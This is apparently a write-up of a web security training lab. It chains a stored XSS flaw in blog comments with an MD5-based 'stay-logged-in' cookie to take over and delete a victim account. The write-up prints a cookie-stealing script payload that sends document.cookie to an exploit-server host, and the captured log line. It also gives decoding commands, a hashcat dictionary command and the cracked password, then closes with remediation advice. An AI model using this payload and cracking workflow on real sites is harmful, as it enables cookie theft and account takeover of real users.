# Lab: Offline Password Cracking (Practitioner)

## 1. Vulnerability Overview

This lab demonstrates how a Stored Cross-Site Scripting (XSS) vulnerability can be chained with weak password hashing to achieve account takeover.

The application stores a persistent `stay-logged-in` cookie containing the username and an MD5 password hash, encoded using Base64.

An attacker can exploit the Stored XSS vulnerability in the blog comment functionality to steal a victim's JavaScript-accessible `stay-logged-in` cookie.

After obtaining the cookie, the attacker can:

1. Decode the Base64-encoded cookie.
2. Extract the victim's password hash.
3. Identify the hashing algorithm.
4. Crack the hash offline or use an authorized hash lookup service.
5. Recover the victim's password.
6. Authenticate as the victim and compromise their account.

**Impact:** Account takeover through Stored XSS and weak password storage.

## 2. Initial Investigation — Persistent Cookie Analysis

First, I logged in using the provided credentials:

```text
Username: wiener
Password: peter
```

Initially, the login response only contained a `session` cookie.

After examining the login form, I discovered the **Stay logged in** checkbox.

I enabled it and submitted the login request again.

### Login Request

```http
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=wiener&password=peter&stay-logged-in=on
```

### Login Response

```http
HTTP/1.1 302 Found
Location: /my-account?id=wiener

Set-Cookie: stay-logged-in=d2llbmVyOjUxZGMzMGRkYzQ3M2Q0M2E2MDExZTllYmJhNmNhNzcw; Expires=Wed, 01 Jan 3000 01:00:00 UTC

Set-Cookie: session=...; Secure; HttpOnly; SameSite=None
```

The application issued two different cookies:

- `session`: Maintains the authenticated session.
- `stay-logged-in`: Supports persistent login functionality.

### 2.1 Decode the Persistent Cookie

The `stay-logged-in` cookie appeared to contain Base64-encoded data.

I decoded it using:

```bash
echo -n 'd2llbmVyOjUxZGMzMGRkYzQ3M2Q0M2E2MDExZTllYmJhNmNhNzcw' | base64 -d
```

Output:

```text
wiener:51dc30ddc473d43a6011e9ebba6ca770
```

The decoded structure was:

```text
username:password_hash
```

To identify the hashing algorithm, I generated the MD5 hash of the known password:

```bash
echo -n 'peter' | md5sum
```

Output:

```text
51dc30ddc473d43a6011e9ebba6ca770
```

The generated hash matched the hash extracted from the cookie.

Therefore, the persistent cookie follows this structure:

```text
Base64(username:MD5(password))
```

**Important:** Base64 is an encoding mechanism, not encryption. Anyone obtaining the cookie can decode its contents.

## 3. Source & Sink Identification

After understanding the cookie structure, I investigated the blog comment functionality.

The blog post contained a comment submission form:

```html
<form action="/post/comment" method="POST">
    <input type="hidden" name="postId" value="10">

    <textarea name="comment"></textarea>

    <input type="text" name="name">
    <input type="email" name="email">
    <input type="text" name="website">

    <button type="submit">Post Comment</button>
</form>
```

The relevant parameters were:

| Parameter | Purpose | HTML output context |
|---|---|---|
| `comment` | Comment content | HTML paragraph |
| `name` | Comment author's name | Anchor text |
| `website` | Author's website | Anchor `href` attribute |

### 3.1 HTML Injection Testing

I initially submitted this harmless HTML payload:

```html
<u>XSS-TEST</u>
```

After refreshing the blog post, the response contained:

```html
<p><u>XSS-TEST</u></p>
```

The browser interpreted the HTML tag instead of displaying it as plain text.

This indicated that the comment content was being rendered as HTML without adequate output encoding.

### 3.2 JavaScript Execution Verification

Next, I submitted:

```html
<script>alert(1)</script>
```

After reloading the blog post, the JavaScript executed and displayed an alert.

This confirmed a Stored XSS vulnerability.

The payload was stored by the application and executed when the affected blog page was viewed.

## 4. Vulnerable Cookie Configuration

During cookie analysis, I noticed an important difference between the two cookies.

| Cookie | HttpOnly | JavaScript accessible |
|---|---|---|
| `session` | Yes | No |
| `stay-logged-in` | No | Yes |

The `session` cookie had the `HttpOnly` attribute, preventing JavaScript from accessing it through `document.cookie`.

However, the `stay-logged-in` cookie did not have this protection.

As a result, JavaScript executing in the application's origin could access the persistent login cookie.

This made the Stored XSS vulnerability useful for stealing authentication-related information.

## 5. Proof of Concept (PoC) — Cookie Theft

The lab provided an exploit server that could receive and record incoming requests.

I used the following JavaScript payload in the comment functionality:

```html
<script>
document.location='//exploit-0af0009a0494398b82d09b5a010700fd.exploit-server.net/'+document.cookie
</script>
```

### 5.1 Payload Breakdown

**Part 1 — Reading cookies**

```javascript
document.cookie
```

Returns cookies accessible to JavaScript in the current document's origin.

For example:

```text
secret=SECRET_VALUE; stay-logged-in=COOKIE_VALUE
```

The `HttpOnly` session cookie is not included.

**Part 2 — Constructing the destination URL**

```javascript
'//exploit-server.net/' + document.cookie
```

The `+` operator concatenates two strings.

The resulting URL contains the cookie data in its path.

**Part 3 — Redirecting the browser**

```javascript
document.location = '...'
```

Changes the browser's current location and navigates it to the exploit server.

The `//` prefix is a protocol-relative URL. The browser uses the current page's protocol.

**Overall behavior:**

1. The victim visits the blog post.
2. The stored JavaScript executes.
3. JavaScript reads accessible cookies.
4. The browser navigates to the exploit server.
5. Cookie data is included in the incoming request URL.
6. The exploit server records the request in its Access log.

## 6. Obtaining Carlos's Cookie

After submitting the cookie-stealing payload, I checked the exploit server's Access log.

I received the following request:

```http
GET /secret=...;%20stay-logged-in=Y2FybG9zOjI2MzIzYzE2ZDVmNGRhYmZmM2JiMTM2ZjI0NjBhOTQz HTTP/1.1
```

The important value was:

```text
stay-logged-in=Y2FybG9zOjI2MzIzYzE2ZDVmNGRhYmZmM2JiMTM2ZjI0NjBhOTQz
```

The `%20` represented an encoded space in the URL.

The exploit server returned HTTP 404, but this did not invalidate the cookie theft. The request had already reached the server and was recorded in its Access log.

## 7. Extracting Carlos's Password Hash

I copied Carlos's `stay-logged-in` cookie and decoded it:

```bash
echo -n 'Y2FybG9zOjI2MzIzYzE2ZDVmNGRhYmZmM2JiMTM2ZjI0NjBhOTQz' | base64 -d
```

Output:

```text
carlos:26323c16d5f4dabff3bb136f2460a943
```

Extracted information:

```text
Username: carlos
Password Hash: 26323c16d5f4dabff3bb136f2460a943
```

## 8. Hash Identification

Before attempting to crack the password, the hash algorithm needed to be identified.

The hash was 32 hexadecimal characters long.

MD5 and NTLM are examples of algorithms that can produce 32-character hexadecimal hashes.

Therefore, hash length alone was not sufficient to confirm the algorithm.

Useful identification tools include:

```bash
hashid -m '26323c16d5f4dabff3bb136f2460a943'
```

Or:

```bash
hash-identifier
```

These tools provide possible hash algorithm matches. Their output should be treated as candidates, not definitive proof.

### 8.1 Verifying the Algorithm

I had already identified the cookie generation mechanism using my own known credentials:

```text
Base64(username:MD5(password))
```

The MD5 hash of `peter` matched the hash extracted from Wiener's cookie.

Since the same application mechanism generated Carlos's persistent cookie, MD5 was the appropriate algorithm to investigate for his hash.

## 9. Password Cracking

I submitted Carlos's MD5 hash to CrackStation and recovered the plaintext password:

```text
Hash:
26323c16d5f4dabff3bb136f2460a943

Cracked Password:
onceuponatime
```

**Note:** CrackStation is an online hash lookup service. For a genuine local offline dictionary attack, Hashcat can be used instead.

Example Hashcat command:

```bash
hashcat -m 0 -a 0 hash.txt rockyou.txt
```

Where:

- `-m 0`: MD5 mode.
- `-a 0`: Dictionary attack.
- `hash.txt`: File containing the target hash.
- `rockyou.txt`: Password wordlist.

The important difference is that offline cracking does not require repeated authentication attempts against the target application.

It therefore avoids application-level login rate limits and account lockout mechanisms.

## 10. Account Takeover

After recovering Carlos's password, the credentials were:

```text
Username: carlos
Password: onceuponatime
```

I used these credentials to authenticate as Carlos.

After successful authentication:

1. Opened the My Account page.
2. Located the Delete account functionality.
3. Submitted the account deletion form.

The lab's final objective is to delete Carlos's account.

## 11. Attack Flow

```text
Identify Persistent Login Cookie
              |
              v
Enable Stay Logged In
              |
              v
Decode Own Cookie
              |
              v
Identify MD5 Hash Structure
              |
              v
Find Stored XSS in Comments
              |
              v
Confirm JavaScript Execution
              |
              v
Steal Carlos's Accessible Cookie
              |
              v
Decode Base64
              |
              v
Extract Carlos's MD5 Hash
              |
              v
Identify Hash Algorithm
              |
              v
Crack Password
              |
              v
Authenticate as Carlos
              |
              v
Delete Carlos's Account
```

## 12. Impact

This vulnerability chain can result in complete account compromise.

Potential impacts include:

- Theft of persistent authentication information.
- Exposure of password hashes.
- Offline password cracking without interacting with the login endpoint.
- Account takeover through recovered credentials.
- Unauthorized access to sensitive account information.
- Unauthorized account modification or deletion.

A Stored XSS vulnerability becomes significantly more dangerous when the application exposes sensitive authentication information to JavaScript.

Additionally, using fast, unsalted MD5 password hashing makes offline password cracking considerably easier.

## 13. Remediation

### 13.1 Prevent Stored XSS

- Apply context-aware output encoding when rendering user-controlled content.
- Sanitize HTML if rich-text comments are required.
- Avoid inserting untrusted content directly into HTML.
- Implement an appropriate Content Security Policy as an additional security layer.

### 13.2 Protect Authentication Cookies

Set sensitive authentication cookies with appropriate attributes:

```http
Set-Cookie: stay-logged-in=...; Secure; HttpOnly; SameSite=Lax
```

`HttpOnly` prevents JavaScript from reading the cookie directly.

### 13.3 Improve Password Storage

Avoid MD5 and other fast general-purpose hashing algorithms for password storage.

Use a dedicated password hashing algorithm such as:

- Argon2id
- bcrypt
- scrypt
- PBKDF2

Use unique salts and appropriate work factors.

### 13.4 Improve Persistent Login Design

Persistent login tokens should be randomly generated, securely stored, revocable, and independent of the user's plaintext password or a fast hash of it.

## 14. Key Learning Points

1. Persistent login cookies can expose sensitive authentication information if designed incorrectly.
2. Base64 is encoding, not encryption.
3. Stored XSS can execute JavaScript in another user's browser.
4. `HttpOnly` prevents JavaScript access to cookies, while `Secure` enforces HTTPS transmission.
5. Cookie theft does not always require stealing the primary session cookie.
6. Hash identification must happen before selecting a cracking mode.
7. Hash length alone cannot reliably identify an algorithm.
8. MD5 is unsuitable for password storage because it is extremely fast to compute.
9. Offline password cracking does not require repeated login attempts against the application.
10. Multiple weaknesses can be chained to produce a much more severe security impact.

---

**Lab:** Offline Password Cracking

**Difficulty:** Practitioner

**Primary Vulnerabilities:** Stored XSS, Weak Password Hashing, Insecure Persistent Authentication Cookie

**Attack Techniques:** Cookie Theft, Base64 Decoding, Hash Identification, Password Cracking, Account Takeover
